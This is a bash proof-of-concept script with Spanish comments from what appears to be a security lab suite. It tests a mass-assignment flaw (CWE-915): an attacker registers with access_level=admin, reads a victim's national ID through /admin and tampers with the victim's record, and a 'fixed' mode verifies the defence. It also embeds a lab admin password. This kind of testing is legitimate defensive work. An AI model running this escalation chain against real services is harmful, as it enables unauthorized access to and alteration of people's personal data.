#!/usr/bin/env bash
# V05 - Mass assignment (CWE-915). Cadena completa: registrarse como admin via
# asignacion masiva y usar ese rol en la zona /admin para leer PII ajena y
# modificar la ficha de una victima. Se comprueba con CODIGOS HTTP reales, no con
# el texto de la respuesta del registro. Compatible con bash 3.2 (macOS).
POC_ID=V05; source "$(dirname "$0")/lib.sh"

# Sufijo unico por ejecucion: ambos modos comparten BD y los PoC corren en
# paralelo, asi que nunca reutilizamos correos ni tocamos filas del seed.
SUF="$$-${RANDOM}-$(date +%s)"

TMP_BODY="$(mktemp)"; trap 'rm -f "$TMP_BODY"' EXIT
CODE=""; BODY=""

# http <metodo> <ruta> <token|-> <cuerpo-json|->  => fija $CODE y $BODY (globales;
# NO se llama por sustitucion de comandos, que correria en subshell con set -u).
http() {
  local method="$1" path="$2" token="$3" data="$4"
  local args=(-s -o "$TMP_BODY" -w '%{http_code}' -X "$method" "$BASE$path")
  [ "$token" != "-" ] && args+=(-H "Authorization: Bearer $token")
  [ "$data" != "-" ] && args+=(-H 'Content-Type: application/json' --data-binary "$data")
  CODE="$(curl "${args[@]}")" || fail "curl no pudo conectar a $BASE$path"
  BODY="$(cat "$TMP_BODY")"
}

# Extrae un campo string de un JSON plano ({"id":"..."} etc.).
json_str() { printf '%s' "$1" | sed -n "s/.*\"$2\":\"\([^\"]*\)\".*/\1/p"; }

# Login de candidato -> token (vacio si falla).
cand_token() { # <email> <password>
  curl -s -X POST "$BASE/api/auth/candidate-login" -H 'Content-Type: application/json' \
    --data-binary "{\"email\":\"$1\",\"password\":\"$2\"}" \
    | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{try{console.log(JSON.parse(s).token||'')}catch{console.log('')}})"
}

VICT_NID="70${SUF//[!0-9]/}0"          # cedula ficticia unica (solo digitos)
ATK_EMAIL="mallory-$SUF@evil.test"
CTRL_EMAIL="nadie-$SUF@evil.test"
PW='Clave-Lab-123'

# --- Victima: candidato con PII, sin cuenta ---
http POST /api/candidates - "{\"name\":\"Victima $SUF\",\"national_id\":\"$VICT_NID\",\"summary\":\"original\"}"; code="$CODE"
[ "$code" = 201 ] || fail "no se pudo crear la victima (HTTP $code)"
VICT_ID="$(json_str "$BODY" id)"
[ -n "$VICT_ID" ] || fail "la victima no devolvio id"

# --- Atacante: se registra CON cuenta y pide access_level=admin ---
http POST /api/candidates - "{\"name\":\"Mallory\",\"email\":\"$ATK_EMAIL\",\"password\":\"$PW\",\"access_level\":\"admin\"}"; code="$CODE"
[ "$code" = 201 ] || fail "registro del atacante fallo (HTTP $code)"
ATK_LEVEL="$(json_str "$BODY" access_level)"
record "registro atacante (access_level pedido=admin)" "HTTP $code -> access_level=$ATK_LEVEL"

# --- Control: candidato normal (sin pedir access_level) ---
http POST /api/candidates - "{\"name\":\"Nadie\",\"email\":\"$CTRL_EMAIL\",\"password\":\"$PW\"}"; code="$CODE"
[ "$code" = 201 ] || fail "registro de control fallo (HTTP $code)"

if [ "$TARGET" = vulnerable ]; then
  [ "$ATK_LEVEL" = admin ] || fail "el registro no acepto access_level=admin (mass assignment no explota)"

  # La puerta /admin existe: un candidato normal recibe 403.
  CTRL_TOK="$(cand_token "$CTRL_EMAIL" "$PW")"; [ -n "$CTRL_TOK" ] || fail "login de control fallo"
  http GET /api/admin/candidates "$CTRL_TOK" -; code="$CODE"
  [ "$code" = 403 ] || fail "un candidato normal deberia recibir 403 en /admin (HTTP $code)"

  # El atacante escalado entra (200) y LEE la PII de la victima.
  ATK_TOK="$(cand_token "$ATK_EMAIL" "$PW")"; [ -n "$ATK_TOK" ] || fail "login del atacante fallo"
  http GET /api/admin/candidates "$ATK_TOK" -; code="$CODE"
  [ "$code" = 200 ] || fail "el atacante escalado deberia entrar a /admin (HTTP $code)"
  printf '%s' "$BODY" | grep -q "$VICT_NID" || fail "no se leyo la cedula de la victima"

  # ...y MODIFICA la ficha de la victima.
  MARK="PWNED-$SUF"
  http PATCH "/api/admin/candidates/$VICT_ID" "$ATK_TOK" "{\"summary\":\"$MARK\"}"; code="$CODE"
  [ "$code" = 200 ] || fail "el PATCH del atacante deberia funcionar (HTTP $code)"

  # Confirmacion independiente: la ficha publica refleja el cambio.
  http GET "/api/candidates/$VICT_ID/card" - -; code="$CODE"
  printf '%s' "$BODY" | grep -q "$MARK" || fail "el cambio no se reflejo en la ficha"

  record "escalada" "control 403 | admin 200 | PII leida | PATCH 200 | ficha modificada"
  pass "escalada efectiva: registro->admin, lectura de PII ajena y modificacion de ficha"
else
  # Fixed: el mismo registro queda como candidate.
  [ "$ATK_LEVEL" = candidate ] || fail "fixed no forzo access_level=candidate (quedo $ATK_LEVEL)"

  # Flujo legitimo: el candidato puede iniciar sesion.
  ATK_TOK="$(cand_token "$ATK_EMAIL" "$PW")"; [ -n "$ATK_TOK" ] || fail "el login legitimo del candidato fallo"

  # Pero NO puede entrar a /admin ni modificar fichas.
  http GET /api/admin/candidates "$ATK_TOK" -; code="$CODE"
  [ "$code" = 403 ] || fail "el candidato no deberia entrar a /admin en fixed (HTTP $code)"
  http PATCH "/api/admin/candidates/$VICT_ID" "$ATK_TOK" "{\"summary\":\"PWNED-$SUF\"}"; code="$CODE"
  [ "$code" = 403 ] || fail "el PATCH deberia ser 403 en fixed (HTTP $code)"
  http GET "/api/candidates/$VICT_ID/card" - -; code="$CODE"
  printf '%s' "$BODY" | grep -q "PWNED-$SUF" && fail "la ficha de la victima cambio en fixed"

  # Sin token -> 401.
  http GET /api/admin/candidates - -; code="$CODE"
  [ "$code" = 401 ] || fail "sin token deberia ser 401 (HTTP $code)"

  # El admin legitimo (recruiter del seed) si entra.
  ADMIN_TOK="$(login_token "$BASE" admin@lab.local admin-root-789)"
  [ -n "$ADMIN_TOK" ] || fail "login del admin legitimo fallo"
  http GET /api/admin/candidates "$ADMIN_TOK" -; code="$CODE"
  [ "$code" = 200 ] || fail "el admin legitimo deberia entrar (HTTP $code)"

  record "defensa" "registro=candidate | login OK | GET 403 | PATCH 403 | sin token 401 | admin 200"
  pass "access_level forzado a candidate; /admin niega al candidato y permite al admin legitimo"
fi
